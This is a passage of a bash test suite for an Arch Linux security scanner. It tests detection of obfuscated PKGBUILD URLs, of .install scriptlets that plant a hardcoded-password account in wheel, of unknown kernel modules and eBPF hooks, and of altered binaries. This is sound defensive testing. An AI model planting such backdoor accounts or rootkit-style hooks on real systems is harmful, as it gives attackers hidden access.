          && "$out" == *"WARNING: deceptive character in a url=/source= host in"* \
          && "$out" == *'\342\200\256'* && "$out" == *'\342\200\213'* ]]; then
        pass "pkgbuild_obfuscation: bidi override / hidden zero-width in a url=/source= URL detected"
    else
        fail "pkgbuild_obfuscation: hidden url/source char not detected, rc=$rc, out: $out"
    fi

    # Sub-test Z3: Pattern 16 false-positive guard — a Cyrillic path in the
    # url= value and in a source=() URL entry (only the HOST is checked, not
    # the path), a Persian pkgdesc and a multi-line Persian optdepends array
    # (U+200C ZWNJ is mandatory orthography), an emoji ZWJ + LRM in the
    # maintainer comment, a one-line helper function followed by more
    # metadata, a Cyrillic-named *local* source file (no ://), a Latin-1
    # accent, an em-dash, and a Cyrillic echo string inside build() must all
    # stay clean. The fixture also ships a .install scriptlet with a
    # look-alike host in a `local url=` — Pattern 16 is PKGBUILD-metadata-
    # only (column-0 url=/source=), so neither the .install file nor an
    # indented in-function url= is scanned.
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-unicode-fp" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ "$out" == *"Clean"* && "$out" != *"WARNING"* ]]; then
        pass "pkgbuild_obfuscation: Persian pkgdesc/optdepends / emoji ZWJ / one-line fn / local non-Latin source / .install url= → no false positive"
    else
        fail "pkgbuild_obfuscation: Pattern 16 false positive on legitimate non-ASCII, rc=$rc, out: $out"
    fi

    # Sub-test Z4: Pattern 17 — a .install post_install that creates a user
    # with a hardcoded password (piped into chpasswd) and adds it to wheel
    # → WARNING for both lines. Modeled on the real 2026-09-14 aur-general
    # incident (x11-qemu-validation): a compromised maintainer's scriptlet
    # planted exactly this backdoor shape.
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-backdoor-account" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 \
          && "$out" == *"WARNING: scriptlet creates/escalates a privileged account in"*'chpasswd'* \
          && "$out" == *"WARNING: scriptlet creates/escalates a privileged account in"*'wheel'* ]]; then
        pass "pkgbuild_obfuscation: .install hardcoded-password backdoor account (chpasswd + wheel) detected"
    else
        fail "pkgbuild_obfuscation: Pattern 17 backdoor account not detected, rc=$rc, out: $out"
    fi

    # Sub-test Z5: Pattern 17 false-positive guard — a non-wheel group add
    # (docker/audio), locking an account (`passwd -l`), and a dynamically
    # generated (openssl-piped) useradd -p password must all stay clean in
    # the .install; the identical wheel/chpasswd text in PKGBUILD's
    # package() must stay clean too, since Pattern 17 is .install-only
    # (package() runs under fakeroot — Pattern 14 already covers a real
    # PKGBUILD escape via sudo).
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-backdoor-account-fp" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ "$out" != *"scriptlet creates/escalates a privileged account"* ]]; then
        pass "pkgbuild_obfuscation: non-wheel group/locked account/dynamic password and PKGBUILD-only text not flagged"
    else
        fail "pkgbuild_obfuscation: Pattern 17 false positive, rc=$rc, out: $out"
    fi
}

# ---------------------------------------------------------------------------
# Test 13: check_kmod — unknown module detection via mocked lsmod
# ---------------------------------------------------------------------------
test_check_kmod() {
    local base_args=(
        --package-list="$SCRIPT_DIR/fake_package_lists/simple.txt"
        --malicious-npm-list="$SCRIPT_DIR/fake_npm_lists/malicious_npm.txt"
        --check-kmod --no-notify
    )
    local out rc=0

    # Helper: create a script that outputs fixed content
    make_cmd_script() {
        local script content
        script=$(mktemp); content="$1"
        printf '#!/bin/sh\nprintf "%%s" "%s"\n' "$content" > "$script"
        chmod +x "$script"; echo "$script"
    }

    local null_dkms
    null_dkms=$(make_cmd_script "")

    # Sub-test A: lsmod with an unknown module → WARNING (exit 2)
    local lsmod_evil
    lsmod_evil=$(make_cmd_script "$(printf 'Module                  Size  Used by\nevil_rootkit_kmod      65536  0\n')")

    rc=0
    out=$(LSMOD_CMD="$lsmod_evil" DKMS_CMD="$null_dkms" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"WARNING"* && "$out" == *"evil_rootkit_kmod"* ]]; then
        pass "check_kmod: unknown module → WARNING (exit 2) with name listed"
    else
        fail "check_kmod: unknown module not detected, rc=$rc"
    fi

    # Sub-test B: empty lsmod + empty dkms → clean
    local lsmod_empty
    lsmod_empty=$(make_cmd_script "$(printf 'Module                  Size  Used by\n')")

    rc=0
    out=$(LSMOD_CMD="$lsmod_empty" DKMS_CMD="$null_dkms" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ "$out" == *"Clean"* && "$out" != *"WARNING"* ]]; then
        pass "check_kmod: empty lsmod/dkms → clean"
    else
        fail "check_kmod: empty lsmod/dkms → expected clean, got: $out"
    fi

    # Sub-test C: DKMS module untracked by pacman, built for two kernels —
    # WARNING + remediation hint (both allowlist and cleanup paths), shown
    # once per module (not once per kernel entry).
    local dkms_evil
    dkms_evil=$(make_cmd_script "$(printf 'evil-driver/1.2.3, 6.18.41-1-lts, x86_64: installed\nevil-driver/1.2.3, 7.1.5-arch1-2, x86_64: installed\n')")

    rc=0
    out=$(LSMOD_CMD="$lsmod_empty" DKMS_CMD="$dkms_evil" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    local hint_count
    hint_count=$(grep -c "pkexec /usr/lib/archcanary/root-helper --allowlist-add=dkms:evil-driver" <<< "$out")
    if [[ $rc -eq 2 && "$out" == *"WARNING: DKMS module from untracked source: evil-driver/1.2.3"* && \
          "$out" == *"pkexec /usr/lib/archcanary/root-helper --allowlist-add=dkms:evil-driver"* && \
          "$out" == *"sudo dkms remove evil-driver/1.2.3 --all"* && \
          "$hint_count" -eq 1 ]]; then
        pass "check_kmod: untracked DKMS module → WARNING + both remediation paths, hint shown once"
    else
        fail "check_kmod: untracked DKMS module hint missing/wrong/duplicated, rc=$rc, hint_count=$hint_count, out: $out"
    fi

    # Sub-test D: DKMS's self-reported module name doesn't match its actual
    # pacman package (the common "-dkms" suffix convention, e.g. module
    # "broadcom-wl" <- package "broadcom-wl-dkms") — must resolve via the
    # module's own dkms.conf ownership, not just `pacman -Qi <bare name>`,
    # or every such package false-positives as untracked.
    local fake_bin
    fake_bin=$(mktemp -d)
    cat > "$fake_bin/pacman" << 'FAKEPACMAN'
#!/bin/sh
case "$1" in
    -Ql) exit 0 ;;
    -Qi) exit 1 ;;
    -Qo)
        case "$2" in
            */broadcom-wl-*/dkms.conf) echo "broadcom-wl-dkms is owned by broadcom-wl-dkms 1.0-1"; exit 0 ;;
            *) exit 1 ;;
        esac
        ;;
    *) exit 1 ;;
esac
FAKEPACMAN
    chmod +x "$fake_bin/pacman"

    local dkms_suffix_mismatch
    dkms_suffix_mismatch=$(make_cmd_script "broadcom-wl/6.30.223.271, 6.18.39-1-arch, x86_64: installed
")

    rc=0
    out=$(PATH="$fake_bin:$PATH" LSMOD_CMD="$lsmod_empty" DKMS_CMD="$dkms_suffix_mismatch" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 0 && "$out" != *"untracked source"* ]]; then
        pass "check_kmod: DKMS module name with -dkms-suffixed package resolved via dkms.conf ownership, not flagged"
    else
        fail "check_kmod: -dkms suffix mismatch incorrectly flagged untracked, rc=$rc, out: $out"
    fi

    rm -f "$null_dkms" "$lsmod_evil" "$lsmod_empty" "$dkms_evil" "$dkms_suffix_mismatch"
    rm -rf "$fake_bin"
}

# ---------------------------------------------------------------------------
# Test: check_pkginteg — ELF vs non-binary mismatch classification
# ---------------------------------------------------------------------------
test_check_pkginteg() {
    local base_args=(
        --package-list="$SCRIPT_DIR/fake_package_lists/simple.txt"
        --malicious-npm-list="$SCRIPT_DIR/fake_npm_lists/malicious_npm.txt"
        --check-pkginteg --no-notify
    )
    local out rc=0
    local elf_bin="$SCRIPT_DIR/fake_pkgbuilds/pkg-elf/helper-bin"

    # Sub-test A: one ELF mismatch + one non-binary mismatch → ELF gets
    # WARNING + reinstall command, non-binary gets softened to info: and
    # doesn't affect severity, exit 1 (only the ELF one counts).
    # Real pacman -Qkk splits output: "backup file:"/summary lines on
    # stdout, the "warning:" lines this check parses on stderr.
    local fake_pacman
    fake_pacman=$(mktemp)
    cat > "$fake_pacman" << EOF
#!/bin/sh
echo "fakepkg-elf: 1 total files, 1 altered files"
echo "fakepkg-conf: 1 total files, 1 altered files"
echo "warning: fakepkg-elf: $elf_bin (SHA256 checksum mismatch)" >&2
echo "warning: fakepkg-conf: /etc/fake.conf (SHA256 checksum mismatch)" >&2
EOF
    chmod +x "$fake_pacman"

    rc=0
    out=$(PACMAN_CMD="$fake_pacman" "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 1 && "$out" == *"warning: fakepkg-elf:"* && "$out" == *"info: fakepkg-conf:"* && \
          "$out" == *"WARNING: binary file(s) changed"* && "$out" == *"sudo pacman -S -- fakepkg-elf"* && \
          "$out" == *"INFO: non-binary mismatches"* && "$out" == *"Packages: fakepkg-conf"* ]]; then
        pass "check_pkginteg: ELF mismatch → WARNING+reinstall, non-binary → info, exit 1"
    else
        fail "check_pkginteg: mixed classification wrong, rc=$rc, out: $out"
    fi

    # Sub-test B: only a non-binary mismatch → exit 0 (clean), no WARNING
    # anywhere — the whole point of the severity split.
    local fake_pacman_nonbin
    fake_pacman_nonbin=$(mktemp)
    cat > "$fake_pacman_nonbin" << 'EOF'
#!/bin/sh
echo "fakepkg-conf: 1 total files, 1 altered files"
echo "warning: fakepkg-conf: /etc/fake.conf (SHA256 checksum mismatch)" >&2
EOF
    chmod +x "$fake_pacman_nonbin"

    rc=0
    out=$(PACMAN_CMD="$fake_pacman_nonbin" "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 0 && "$out" == *"info: fakepkg-conf:"* && "$out" != *"WARNING: binary"* ]]; then
        pass "check_pkginteg: only non-binary mismatch → exit 0 (clean), no WARNING"
    else
        fail "check_pkginteg: non-binary-only should be clean, rc=$rc, out: $out"
    fi

    rm -f "$fake_pacman" "$fake_pacman_nonbin"
}

# ---------------------------------------------------------------------------
# Test 14: check_bpftool — unknown loader detection + allowlist (lsm and
#          non-lsm hook types both resolve via pacman -Qo / the allowlist)
# ---------------------------------------------------------------------------
test_check_bpftool_allowlist() {
    local base_args=(
        --package-list="$SCRIPT_DIR/fake_package_lists/simple.txt"
        --malicious-npm-list="$SCRIPT_DIR/fake_npm_lists/malicious_npm.txt"
        --check-bpftool --no-notify
    )
    local out rc=0

    # A real, long-running, non-pacman-owned binary so /proc/<pid>/exe
    # resolves to something `pacman -Qo` genuinely doesn't own.
    local tmpdir loader_bin loader_pid
    tmpdir=$(mktemp -d)
    loader_bin="$tmpdir/test-loader"
    cp "$(command -v sleep)" "$loader_bin"
    "$loader_bin" 30 &
    loader_pid=$!
    sleep 0.3

    local fake_bpftool
    fake_bpftool=$(mktemp)
    cat > "$fake_bpftool" <<SCRIPT
#!/bin/sh
if [ "\$1" = "prog" ]; then
  cat <<PROGS
5: lsm  name my_hook  tag 1234567890abcdef  gpl
        loaded_at 2026-07-03T12:00:00+0200  uid 0
        xlated 100B  jited 100B  memlock 4096B
        pids test-loader($loader_pid)
PROGS
fi
SCRIPT
    chmod +x "$fake_bpftool"

    # Sub-test A: unknown non-pacman LSM loader, no allowlist → WARNING (exit 1)
    rc=0
    out=$(BPFTOOL_CMD="$fake_bpftool" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 1 && "$out" == *"WARNING"* && "$out" == *"test-loader"* ]]; then
        pass "check_bpftool: unknown lsm loader → WARNING (exit 1)"
    else
        fail "check_bpftool: unknown lsm loader → expected WARNING+exit1, got rc=$rc, out: $out"
    fi

    # Sub-test A2: WARNING output is followed by the allowlist remediation hint
    if [[ "$out" == *"pkexec /usr/lib/archcanary/root-helper --allowlist-add=bpftool:"* ]]; then
        pass "check_bpftool: allowlist hint present in WARNING output"
    else
        fail "check_bpftool: allowlist hint missing from WARNING output, got: $out"
    fi

    # Sub-test B: same loader, allowlisted by basename → INFO only, exit 0
    local allow_file
    allow_file=$(mktemp)
    printf 'test-loader\n' > "$allow_file"
    rc=0
    out=$(BPFTOOL_CMD="$fake_bpftool" BPFTOOL_ALLOWLIST_FILE="$allow_file" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 0 && "$out" == *"allowlisted"* && "$out" != *"WARNING"* ]]; then
        pass "check_bpftool: allowlisted lsm loader → INFO only, exit 0 (clean)"
    else
        fail "check_bpftool: allowlisted lsm loader → expected INFO+exit0, got rc=$rc, out: $out"
    fi

    # Sub-test C: a non-lsm stealth type (tracepoint) held by a pacman-owned
    # binary — the ananicy-cpp case — resolves to INFO, exit 0. Uses a real
    # coreutils `sleep` so `/proc/<pid>/exe` is genuinely pacman-owned.
    local pac_pid fake_bpftool_tp
    sleep 30 &
    pac_pid=$!
    sleep 0.3
    fake_bpftool_tp=$(mktemp)
    cat > "$fake_bpftool_tp" <<SCRIPT
#!/bin/sh
if [ "\$1" = "prog" ]; then
  cat <<PROGS
7: tracepoint  name watch_exec  tag abcdef1234567890  gpl
        loaded_at 2026-08-30T12:00:00+0200  uid 0
        xlated 200B  jited 200B  memlock 4096B
        pids sleep($pac_pid)
PROGS
fi
SCRIPT
    chmod +x "$fake_bpftool_tp"
    rc=0
    out=$(BPFTOOL_CMD="$fake_bpftool_tp" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 0 && "$out" == *"INFO: eBPF hook types present (tracepoint)"* && "$out" != *"WARNING"* ]]; then
        pass "check_bpftool: pacman-owned tracepoint loader → INFO only, exit 0"
    else
        fail "check_bpftool: pacman-owned tracepoint loader → expected INFO+exit0, got rc=$rc, out: $out"
    fi

    # Sub-test D: the same tracepoint program held by an unknown (non-pacman)
    # binary → WARNING naming the hook type, exit 1.
    local fake_bpftool_tp_unknown
    fake_bpftool_tp_unknown=$(mktemp)
    cat > "$fake_bpftool_tp_unknown" <<SCRIPT
#!/bin/sh
if [ "\$1" = "prog" ]; then
  cat <<PROGS
7: tracepoint  name watch_exec  tag abcdef1234567890  gpl
        loaded_at 2026-08-30T12:00:00+0200  uid 0
        xlated 200B  jited 200B  memlock 4096B
        pids test-loader($loader_pid)
PROGS
fi
SCRIPT
    chmod +x "$fake_bpftool_tp_unknown"
    rc=0
    out=$(BPFTOOL_CMD="$fake_bpftool_tp_unknown" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 1 && "$out" == *"stealth-associated program types present: tracepoint"* \
          && "$out" == *"test-loader"* ]]; then
        pass "check_bpftool: unknown tracepoint loader → WARNING (exit 1)"
    else
        fail "check_bpftool: unknown tracepoint loader → expected WARNING+exit1, got rc=$rc, out: $out"
    fi

    # Sub-test F: kprobe on a rootkit-associated function (perf show) — the
    # OpenSnitch case. Unknown holder warns; allowlisted holder → INFO, exit 0.
    local fake_bpftool_perf
    fake_bpftool_perf=$(mktemp)
    cat > "$fake_bpftool_perf" <<SCRIPT
#!/bin/sh
if [ "\$1" = "perf" ]; then
  echo "pid $loader_pid  fd 18: prog_id 2155  kprobe  func tcp_v4_connect  offset 0"
fi
SCRIPT
    chmod +x "$fake_bpftool_perf"
    rc=0
    out=$(BPFTOOL_CMD="$fake_bpftool_perf" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 1 && "$out" == *"WARNING: kprobes on rootkit-associated"* ]]; then
        pass "check_bpftool: unknown kprobe holder on tcp_v4_connect → WARNING (exit 1)"
    else
        fail "check_bpftool: unknown kprobe holder → expected WARNING+exit1, got rc=$rc, out: $out"
    fi
    rc=0
    out=$(BPFTOOL_CMD="$fake_bpftool_perf" BPFTOOL_ALLOWLIST_FILE="$allow_file" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 0 && "$out" == *"all held by allowlisted loaders"* && "$out" != *"WARNING"* ]]; then
        pass "check_bpftool: allowlisted kprobe holder → INFO only, exit 0"
    else
        fail "check_bpftool: allowlisted kprobe holder → expected INFO+exit0, got rc=$rc, out: $out"
    fi

    # Sub-test E: a tracepoint prog held by BOTH a pacman-owned and an unknown
    # process → WARNING, but the "Unknown loaders" line lists only the unresolved
    # one (regression guard: a resolved pacman-owned loader must not be labelled
    # unknown).
    local fake_bpftool_mixed unk_line
    fake_bpftool_mixed=$(mktemp)
    cat > "$fake_bpftool_mixed" <<SCRIPT
#!/bin/sh
if [ "\$1" = "prog" ]; then
  cat <<PROGS
7: tracepoint  name watch_exec  tag abcdef1234567890  gpl
        loaded_at 2026-08-30T12:00:00+0200  uid 0
        xlated 200B  jited 200B  memlock 4096B
        pids sleep($pac_pid),test-loader($loader_pid)
PROGS
fi
SCRIPT
    chmod +x "$fake_bpftool_mixed"
    rc=0
    out=$(BPFTOOL_CMD="$fake_bpftool_mixed" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    unk_line=$(grep 'Unknown loaders:' <<<"$out" || true)
    if [[ $rc -eq 1 && "$unk_line" == *"test-loader"* && "$unk_line" != *"sleep("* ]]; then
        pass "check_bpftool: WARNING 'Unknown loaders' excludes resolved pacman-owned loaders"
    else
        fail "check_bpftool: mixed loaders → expected only the unknown one listed, got rc=$rc line: $unk_line"
    fi

    kill "$loader_pid" "$pac_pid" 2>/dev/null || true
    wait "$loader_pid" "$pac_pid" 2>/dev/null || true
    rm -f "$fake_bpftool" "$allow_file" "$fake_bpftool_tp" "$fake_bpftool_tp_unknown" "$fake_bpftool_mixed"
    rm -rf "$tmpdir"
}

# ---------------------------------------------------------------------------
# Test 15: _bundled_list_path falls back to the system-lib dir when the
#          running script has no bundled data files next to it (the
#          /usr/bin/archcanary packaged layout — only /usr/lib/archcanary/
#          carries the bundled lists, not /usr/bin/).
# ---------------------------------------------------------------------------
test_bundled_list_path_usr_bin_layout() {
    local isolated_bin sys_lib fake_home
    isolated_bin=$(mktemp -d)
    sys_lib=$(mktemp -d)
    fake_home=$(mktemp -d)

    cp "$REPO_DIR/archcanary.sh" "$isolated_bin/archcanary.sh"
    chmod +x "$isolated_bin/archcanary.sh"
    cp "$SCRIPT_DIR/fake_npm_lists/malicious_npm.txt" "$sys_lib/malicious_npm_packages.txt"

    local out rc=0
    out=$(HOME="$fake_home" XDG_CONFIG_HOME="$fake_home/.config" \
        ARCHCANARY_SYSTEM_LIB="$sys_lib" \
        "$isolated_bin/archcanary.sh" \
        --package-list="$SCRIPT_DIR/fake_package_lists/simple.txt" \
        --no-notify 2>&1) || rc=$?

    if [[ "$out" == *"Packages checked:"* && "$out" != *"Malicious npm package list not found"* ]]; then
        pass "bundled_list_path: /usr/bin-style layout resolves npm list via system-lib fallback"
    else
        fail "bundled_list_path: expected fallback resolution to succeed, got: $out"
    fi

    rm -rf "$isolated_bin" "$sys_lib" "$fake_home"
}

# ---------------------------------------------------------------------------
# lib/archcanary-root-install.sh's bundled-list seeding loop must leave
# /usr/lib/archcanary/*.txt world-readable regardless of root's umask at
# install time. Regression coverage for a real bug: plain `cp` (no explicit
# mode) inherits the invoking (root) shell's umask, and a restrictive umask
# (0027, reported live) left these files 640 root:root -- unreadable by any
# non-root user, breaking _bundled_list_path's system-lib fallback for every
# local user but root. This only exercises the seeding loop itself (safe to
# run unprivileged against a temp dir) -- not the rest of the root-only
# installer, which needs real root and isn't run by this suite.
# ---------------------------------------------------------------------------
test_root_install_bundled_lists_world_readable() {
    local fake_repo fake_lib snippet f mode
    fake_repo=$(mktemp -d)
    fake_lib=$(mktemp -d)
    mkdir -p "$fake_repo/lists"
    for f in package_list.txt malicious_npm_packages.txt chaos_rat_packages.txt \
             malicious_russian_spam_packages.txt community_reports.txt; do
        echo "dummy" > "$fake_repo/lists/$f"
    done

    snippet=$(sed -n '/^    for _list in package_list\.txt/,/^    done$/p' \
        "$REPO_DIR/lib/archcanary-root-install.sh")

    ( umask 0027
      REPO_DIR="$fake_repo" SYSTEM_LIB="$fake_lib"
      eval "$snippet" )

    local bad=()
    for f in package_list.txt malicious_npm_packages.txt chaos_rat_packages.txt \
             malicious_russian_spam_packages.txt community_reports.txt; do
        mode=$(stat -c '%a' "$fake_lib/$f" 2>/dev/null)
        [[ "$mode" == "644" ]] || bad+=("$f:${mode:-missing}")
    done

    if [[ ${#bad[@]} -eq 0 ]]; then
        pass "root_install: bundled list files are 644 regardless of umask at install time"
    else
        fail "root_install: expected 644 on all bundled lists, got: ${bad[*]}"
    fi

    rm -rf "$fake_repo" "$fake_lib"
}

# ---------------------------------------------------------------------------
# RESULT banner wording — regression coverage for a real report: a scan
# where every check that ran was clean, and the only reason for a non-zero
# exit code was an optional/root-only check being skipped, still printed
# the same "RESULT: WARNINGS" banner as a genuine finding. Confusingly
# alarming for what amounts to "nothing wrong, just incomplete."
# ---------------------------------------------------------------------------
test_result_banner_skip_only_wording() {
    local base_args=(
        --package-list="$SCRIPT_DIR/fake_package_lists/simple.txt"
        --malicious-npm-list="$SCRIPT_DIR/fake_npm_lists/malicious_npm.txt"
        --no-notify --color=never
    )
    local out rc=0

    # Sub-test A: nothing found, but a check was skipped (needs root) —
    # banner must say CLEAN (INCOMPLETE), not WARNINGS.
    rc=0
    out=$("$REPO_DIR/archcanary.sh" "${base_args[@]}" --check-lynis 2>&1) || rc=$?
    if [[ $rc -eq 1 && "$out" == *"RESULT: CLEAN (INCOMPLETE)"* && "$out" != *"RESULT: WARNINGS"* ]]; then
        pass "result_banner: skip-only exit 1 shows CLEAN (INCOMPLETE), not WARNINGS"
    else
        fail "result_banner: expected CLEAN (INCOMPLETE) wording, rc=$rc, out: $out"
    fi

    # Sub-test B: a real code-1 finding (unknown bpftool LSM loader) must
    # still say WARNINGS — the softer wording must not mask an actual hit.
    local tmpdir loader_bin loader_pid fake_bpftool
    tmpdir=$(mktemp -d)
    loader_bin="$tmpdir/test-loader"
    cp "$(command -v sleep)" "$loader_bin"
    "$loader_bin" 30 &
    loader_pid=$!
    sleep 0.3
    fake_bpftool=$(mktemp)
    cat > "$fake_bpftool" <<SCRIPT
#!/bin/sh
if [ "\$1" = "prog" ]; then
  cat <<PROGS
5: lsm  name my_hook  tag 1234567890abcdef  gpl
        loaded_at 2026-07-03T12:00:00+0200  uid 0
        xlated 100B  jited 100B  memlock 4096B
        pids test-loader($loader_pid)
PROGS
fi
SCRIPT
    chmod +x "$fake_bpftool"

    rc=0
    out=$(BPFTOOL_CMD="$fake_bpftool" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" --check-bpftool 2>&1) || rc=$?
    kill "$loader_pid" 2>/dev/null || true
    rm -rf "$tmpdir" "$fake_bpftool"
    if [[ $rc -eq 1 && "$out" == *"RESULT: WARNINGS"* && "$out" != *"CLEAN (INCOMPLETE)"* ]]; then
        pass "result_banner: real code-1 finding still shows WARNINGS"
    else
        fail "result_banner: real finding should still say WARNINGS, rc=$rc, out: $out"
    fi

    # Sub-test C: lynis pulled in only via --full (never asked for directly)
    # and not installed — must not appear in the "optional check(s) skipped"
    # line. Root-only checks (bpftool/kmod, also enabled by --full) still make
    # the scan INCOMPLETE on their own; the point here is specifically that
    # lynis's absence doesn't also get blamed.
    rc=0
    out=$("$REPO_DIR/archcanary.sh" "${base_args[@]}" --full 2>&1) || rc=$?
    if [[ "$out" != *"optional check(s) skipped"*"lynis"* ]]; then
        pass "result_banner: --full doesn't blame missing lynis unless --check-lynis was explicit"
    else
        fail "result_banner: lynis should not appear in optional-skip line under bare --full, out: $out"
    fi
}

# ---------------------------------------------------------------------------
# --doctor: stale user-level bash completion silently shadowing a correct
# system-level one — reported live (bash's dynamic loader checks the user
# completions dir first, so a plain install done once and never repeated
# after switching to --system/package installs leaves the wrong flags
# completing forever, with no obvious symptom).
# ---------------------------------------------------------------------------
test_doctor_stale_completion() {
    local fake_home out
    fake_home=$(mktemp -d)
    mkdir -p "$fake_home/.local/share/bash-completion/completions" "$fake_home/.config/archcanary"

    local sys_completion
    sys_completion=$(mktemp)
    printf 'system version content\n' > "$sys_completion"

    # Sub-test A: user copy differs from system copy → WARN with the exact
    # fix command.
    printf 'stale user version content\n' > "$fake_home/.local/share/bash-completion/completions/archcanary"
    out=$(HOME="$fake_home" XDG_DATA_HOME="$fake_home/.local/share" XDG_CONFIG_HOME="$fake_home/.config" \
        ARCHCANARY_SYS_COMPLETION="$sys_completion" \
        "$REPO_DIR/archcanary.sh" --doctor=user 2>&1) || true
    if [[ "$out" == *"bash completion (user copy differs from system copy)"* && "$out" == *"install -Dm644 \"$sys_completion\" \"$fake_home/.local/share/bash-completion/completions/archcanary\""* ]]; then
        pass "doctor: stale user completion copy detected, fix hint present"
    else
        fail "doctor: expected stale-completion WARN, out: $out"
    fi

    # Sub-test B: user copy matches system copy → no warning.
    cp "$sys_completion" "$fake_home/.local/share/bash-completion/completions/archcanary"
    out=$(HOME="$fake_home" XDG_DATA_HOME="$fake_home/.local/share" XDG_CONFIG_HOME="$fake_home/.config" \
        ARCHCANARY_SYS_COMPLETION="$sys_completion" \
        "$REPO_DIR/archcanary.sh" --doctor=user 2>&1) || true
    if [[ "$out" != *"bash completion"* ]]; then
        pass "doctor: matching completion copies → no false positive"
    else
        fail "doctor: in-sync completion copies should not warn, out: $out"
    fi

    # Sub-test C: only the user copy exists (plain install, no --system ever
    # run) → nothing to shadow, no warning.
    out=$(HOME="$fake_home" XDG_DATA_HOME="$fake_home/.local/share" XDG_CONFIG_HOME="$fake_home/.config" \
        ARCHCANARY_SYS_COMPLETION="/nonexistent-sys-completion-xyz" \
        "$REPO_DIR/archcanary.sh" --doctor=user 2>&1) || true
    if [[ "$out" != *"bash completion"* ]]; then
        pass "doctor: user-only install (no system copy) → no false positive"
    else
        fail "doctor: user-only completion copy should not warn, out: $out"
    fi

    rm -rf "$fake_home"
    rm -f "$sys_completion"
}

# ---------------------------------------------------------------------------
# --doctor's yay init.lua staleness check — regression coverage for the same
# drift class as test_doctor_stale_completion, but for
# ~/.config/yay/init.lua. install.sh never overwrites an existing init.lua
# (see docs/my-setup.md, "yay 13.0 integration"), so a user who adopted the
# hooks before a later archcanary release changed them would otherwise never
# be told their copy is behind.
# ---------------------------------------------------------------------------
test_doctor_stale_yay_init() {
    local fake_home out

    # Sub-test A: current version marker present -> OK, no warning.
    fake_home=$(mktemp -d)
    mkdir -p "$fake_home/.config/yay"
    cp "$REPO_DIR/configs/yay-init.lua" "$fake_home/.config/yay/init.lua"
    out=$(XDG_CONFIG_HOME="$fake_home/.config" "$REPO_DIR/archcanary.sh" --doctor=external 2>&1) || true
    if [[ "$out" == *"[ OK ]  yay init.lua"* && "$out" != *"outdated"* ]]; then
        pass "doctor: current yay init.lua marker -> OK, no false positive"
    else
        fail "doctor: expected OK for current yay init.lua, out: $out"
    fi
    rm -rf "$fake_home"

    # Sub-test B: an older, unversioned marker (pre-(vN) convention) -> WARN
    # with the exact re-copy fix command.
    fake_home=$(mktemp -d)
    mkdir -p "$fake_home/.config/yay"
    sed -E 's/ \(v[0-9]+\)\.$/./' "$REPO_DIR/configs/yay-init.lua" > "$fake_home/.config/yay/init.lua"
    out=$(XDG_CONFIG_HOME="$fake_home/.config" "$REPO_DIR/archcanary.sh" --doctor=external 2>&1) || true
    if [[ "$out" == *"yay init.lua"*"(outdated)"* && "$out" == *"cp "*"configs/yay-init.lua"* ]]; then
        pass "doctor: outdated yay init.lua marker -> WARN with fix hint"
    else
        fail "doctor: expected outdated-yay-init WARN, out: $out"
    fi
    rm -rf "$fake_home"

    # Sub-test C: no init.lua at all (not a yay user, or never adopted the
    # hooks) -> optional, not a failure.
    fake_home=$(mktemp -d)
    mkdir -p "$fake_home/.config"
    out=$(XDG_CONFIG_HOME="$fake_home/.config" "$REPO_DIR/archcanary.sh" --doctor=external 2>&1) || true
    if [[ "$out" == *"[OPT ]  yay init.lua"* ]]; then
        pass "doctor: missing yay init.lua -> optional, no false positive"
    else
        fail "doctor: expected OPT for missing yay init.lua, out: $out"
    fi
    rm -rf "$fake_home"
}

# ---------------------------------------------------------------------------
# test_yay_hook_printf_hex — configs/yay-init.lua's _archcanary_has_printf_hex
# is a Lua port of check_pkgbuild_caches Pattern 4 and hard-aborts the yay
# install on a match, so its false-positive surface matters more than the
# bash side's. Regression guard: a coloured `printf '\033[1m...'` (246 real
# AUR packages) must not trip it; byte-assembly obfuscation still must.
# ---------------------------------------------------------------------------
test_yay_hook_printf_hex() {
    local lua
    lua=$(command -v lua5.4 || command -v lua || command -v luajit) || {
        pass "yay_hook_printf_hex: no Lua interpreter, skipped"
        return
    }
    local drv
    drv=$(mktemp)
    {
        sed -n '/^local _ARCHCANARY_PIPE_SHELLS/,/^end$/p' "$REPO_DIR/configs/yay-init.lua"
        sed -n '/^local function _archcanary_pipe_to_shell/,/^end$/p' "$REPO_DIR/configs/yay-init.lua"
        sed -n '/^local function _archcanary_has_printf_hex/,/^end$/p' \
            "$REPO_DIR/configs/yay-init.lua"
        echo 'print(_archcanary_has_printf_hex(arg[1]) and "FLAG" or "clean")'
    } > "$drv"
    local ok=1
    #                                                       want    PKGBUILD fragment
    [[ "$("$lua" "$drv" 'printf "\033[1;34m==>\033[0m x\n"')"       == clean ]] || ok=0
